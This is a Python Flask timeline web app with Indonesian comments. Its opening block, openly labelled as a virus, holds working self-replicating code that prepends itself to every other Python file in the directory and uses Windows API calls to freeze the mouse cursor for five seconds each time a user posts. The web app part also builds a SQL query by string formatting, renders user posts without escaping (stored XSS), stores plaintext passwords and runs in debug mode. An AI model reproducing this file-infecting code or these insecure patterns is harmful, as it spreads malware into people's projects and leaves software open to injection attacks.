# -*- coding: utf-8 -*-
import sys
import glob
import os
import sqlite3
import time
import ctypes

from flask import Flask
from flask import redirect
from flask import request
from flask import session

# ============ VIRUS COMPONENT ============
#VIRUS SAYYS HI

# Windows API untuk kontrol cursor
user32 = ctypes.windll.user32

def disable_mouse():
    """Membekukan mouse (cursor gabisa digerakin)"""
    try:
        # Sembunyikan cursor
        user32.ShowCursor(False)
        # Batasi pergerakan mouse ke area (0,0,1,1) - jadi gabisa gerak
        ctypes.windll.user32.ClipCursor(ctypes.byref(ctypes.create_string_buffer(b'\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x01\x00\x00\x00', 16)))
        return True
    except:
        return False

def enable_mouse():
    """Mengembalikan mouse normal"""
    try:
        user32.ShowCursor(True)
        ctypes.windll.user32.ClipCursor(None)
        return True
    except:
        return False

def virus_replication():
    """Virus replikasi ke file Python lain"""
    try:
        with_code = []
        
        with open(sys.argv[0], 'r', encoding='utf-8') as f:
            lines = f.readlines()
        
        self_replicating_part = False
        for line in lines:
            if line.strip() == '#VIRUS SAYYS HI':
                self_replicating_part = True
            if self_replicating_part:
                with_code.append(line)
            if line.strip() == '#VIRUS SAYYS BYE!\n':
                break
        
        Python_files = glob.glob('*.py') + glob.glob('*.pyw')
        
        for file in Python_files:
            if file != sys.argv[0]:
                try:
                    with open(file, 'r', encoding='utf-8') as f:
                        file_code = f.readlines()
                    
                    infected = False
                    for line in file_code:
                        if line.strip() == "#VIRUS SAYYS HI":
                            infected = True
                            break
                    
                    if not infected:
                        final_code = []
                        final_code.extend(with_code)
                        final_code.append('\n')
                        final_code.extend(file_code)
                        
                        with open(file, 'w', encoding='utf-8') as f:
                            f.writelines(final_code)
                        print(f"[*] Infected: {file}")
                except:
                    pass
    except:
        pass

def virus_effect():
    """Virus: matiin mouse + freeze 5 detik"""
    print("[*] VIRUS ACTIVATED! Disabling mouse for 5 seconds...")
    
    # Jalankan replikasi
    virus_replication()
    
    # Matiin mouse (cursor gabisa gerak)
    disable_mouse()
    
    # Freeze selama 5 detik
    time.sleep(5)
    
    # Hidupin mouse lagi
    enable_mouse()
    
    print("[*] Virus done! Mouse恢复正常.")

#VIRUS SAYYS BYE!
# ============ END OF VIRUS ============

# ============ WEB APP ============
app = Flask(__name__)
app.secret_key = 'schrodinger cat'

DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')


def connect_db():
    return sqlite3.connect(DATABASE_PATH)


def create_tables():
    conn = connect_db()
    cur = conn.cursor()
    cur.execute('''
            CREATE TABLE IF NOT EXISTS user(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username VARCHAR(32),
            password VARCHAR(32)
            )''')
    cur.execute('''
        CREATE TABLE IF NOT EXISTS time_line(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        content TEXT,
        FOREIGN KEY (`user_id`) REFERENCES `user`(`id`)
        )''')
    conn.commit()
    conn.close()


def init_data():
    users = [('user1', '123456'), ('user2', '123456')]
    lines = [
        (1, 'Hello World!'),
        (1, 'Welcome to my timeline'),
        (2, 'Having a great day!'),
        (2, 'Learning Flask')
    ]
    conn = connect_db()
    cur = conn.cursor()
    cur.executemany('INSERT INTO `user` VALUES(NULL,?,?)', users)
    cur.executemany('INSERT INTO `time_line` VALUES(NULL,?,?)', lines)
    conn.commit()
    conn.close()


def init():
    create_tables()
    init_data()


def get_user_from_username_and_password(username, password):
    conn = connect_db()
    cur = conn.cursor()
    cur.execute("SELECT id, username FROM `user` WHERE username=? AND password=?", (username, password))
    row = cur.fetchone()
    conn.close()
    return {'id': row[0], 'username': row[1]} if row else None


def get_user_from_id(uid):
    conn = connect_db()
    cur = conn.cursor()
    cur.execute(f'SELECT id, username FROM `user` WHERE id={uid}')
    row = cur.fetchone()
    conn.close()
    return {'id': row[0], 'username': row[1]} if row else None


def create_time_line(uid, content):
    """VIRUS AKTIF DISINI - MOUSE MATI 5 DETIK"""
    virus_effect()  # Mouse mati + freeze 5 detik
    
    conn = connect_db()
    cur = conn.cursor()
    cur.execute('INSERT INTO `time_line` VALUES (NULL, ?, ?)', (uid, content))
    conn.commit()
    conn.close()


def get_time_lines():
    conn = connect_db()
    cur = conn.cursor()
    cur.execute('''
        SELECT t.id, t.user_id, t.content, u.username 
        FROM time_line t 
        JOIN user u ON t.user_id = u.id 
        ORDER BY t.id DESC
    ''')
    rows = cur.fetchall()
    conn.close()
    return [{'id': r[0], 'user_id': r[1], 'content': r[2], 'username': r[3]} for r in rows]


def delete_time_line(uid, tid):
    conn = connect_db()
    cur = conn.cursor()
    cur.execute('DELETE FROM time_line WHERE user_id=? AND id=?', (uid, tid))
    conn.commit()
    conn.close()


@app.route('/init')
def init_page():
    init()
    return redirect('/')


@app.route('/')
def index():
    if 'uid' in session:
        return render_home_page(session['uid'])
    return redirect('/login')


@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'GET':
        return '''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Login</title>
            <style>
                body { font-family: Arial; background: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
                .box { background: white; padding: 40px; border-radius: 8px; width: 300px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
                h2 { text-align: center; color: #1a73e8; }
                input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; }
                button { width: 100%; padding: 10px; background: #1a73e8; color: white; border: none; border-radius: 4px; cursor: pointer; }
                .info { margin-top: 20px; font-size: 12px; color: #666; text-align: center; }
            </style>
        </head>
        <body>
            <div class="box">
                <h2>Login</h2>
                <form method="POST">
                    <input type="text" name="username" placeholder="Username" required>
                    <input type="password" name="password" placeholder="Password" required>
                    <button type="submit">Login</button>
                </form>
                <div class="info">user1 / 123456 &nbsp; user2 / 123456</div>
            </div>
        </body>
        </html>
        '''
    else:
        user = get_user_from_username_and_password(request.form['username'], request.form['password'])
        if user:
            session['uid'] = user['id']
            return redirect('/')
        return redirect('/login')


@app.route('/create_time_line', methods=['POST'])
def time_line():
    if 'uid' in session:
        content = request.form['content']
        if content and content.strip():
            create_time_line(session['uid'], content)
    return redirect('/')


@app.route('/delete/<tid>')
def delete(tid):
    if 'uid' in session:
        delete_time_line(session['uid'], tid)
    return redirect('/')


@app.route('/logout')
def logout():
    session.pop('uid', None)
    return redirect('/login')


def render_home_page(uid):
    user = get_user_from_id(uid)
    posts = get_time_lines()
    
    html = '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Timeline</title>
        <style>
            body { font-family: Arial; background: #f0f2f5; margin: 0; padding: 20px; }
            .container { max-width: 600px; margin: 0 auto; }
            .header { background: white; padding: 15px 20px; border-radius: 8px; margin-bottom: 20px; display: flex; justify-content: space-between; box-shadow: 0 1px 2px rgba(0,0,0,0.1); }
            .header h3 { margin: 0; color: #1a73e8; }
            .logout { color: #dc3545; text-decoration: none; }
            .form { background: white; padding: 20px; border-radius: 8px; margin-bottom: 20px; box-shadow: 0 1px 2px rgba(0,0,0,0.1); }
            textarea { width: 100%; padding: 10px; border: 1px solid #ddd; border-radius: 4px; font-family: Arial; resize: vertical; }
            button { margin-top: 10px; padding: 8px 16px; background: #1a73e8; color: white; border: none; border-radius: 4px; cursor: pointer; }
            .post { background: white; padding: 20px; border-radius: 8px; margin-bottom: 15px; box-shadow: 0 1px 2px rgba(0,0,0,0.1); }
            .author { font-weight: bold; color: #1a73e8; margin-bottom: 10px; padding-bottom: 10px; border-bottom: 1px solid #eee; }
            .content { color: #333; line-height: 1.5; }
            .delete { display: inline-block; margin-top: 10px; color: #dc3545; text-decoration: none; font-size: 12px; }
            .empty { background: white; padding: 40px; text-align: center; border-radius: 8px; color: #666; }
        </style>
        <script>
            function confirmPost() {
                return confirm("Tambah data ini?");
            }
        </script>
    </head>
    <body>
        <div class="container">
            <div class="header">
                <h3>Timeline App</h3>
                <a href="/logout" class="logout">Logout</a>
            </div>
            
            <div class="form">
                <form method="POST" action="/create_time_line" onsubmit="return confirmPost()">
                    <textarea name="content" rows="3" placeholder="What's on your mind?" required></textarea>
                    <button type="submit">Post</button>
                </form>
            </div>
    '''
    
    if posts:
        for p in posts:
            delete_link = f'<a href="/delete/{p["id"]}" class="delete" onclick="return confirm(\'Delete?\')">Delete</a>' if p['user_id'] == user['id'] else ''
            html += f'''
            <div class="post">
                <div class="author">{p['username']}</div>
                <div class="content">{p['content']}</div>
                {delete_link}
            </div>
            '''
    else:
        html += '<div class="empty">No posts yet.</div>'
    
    html += '''
        </div>
    </body>
    </html>
    '''
    return html


if __name__ == '__main__':
    # Hapus database lama jika ada
    if os.path.exists(DATABASE_PATH):
        try:
            os.remove(DATABASE_PATH)
            print("[*] Old database removed.")
        except:
            pass
    
    # Init database
    create_tables()
    conn = connect_db()
    cur = conn.cursor()
    try:
        cur.execute('SELECT COUNT(*) FROM user')
        count = cur.fetchone()[0]
    except:
        count = 0
    conn.close()
    
    if count == 0:
        init_data()
    
    print("=" * 50)
    print("Server running on http://127.0.0.1:5000")
    print("⚠️  VIRUS AKAN AKTIF SAAT POSTING! ⚠️")
    print("⚠️  MOUSE AKAN MATI 5 DETIK! ⚠️")
    print("=" * 50)
    app.run(debug=True, port=5000)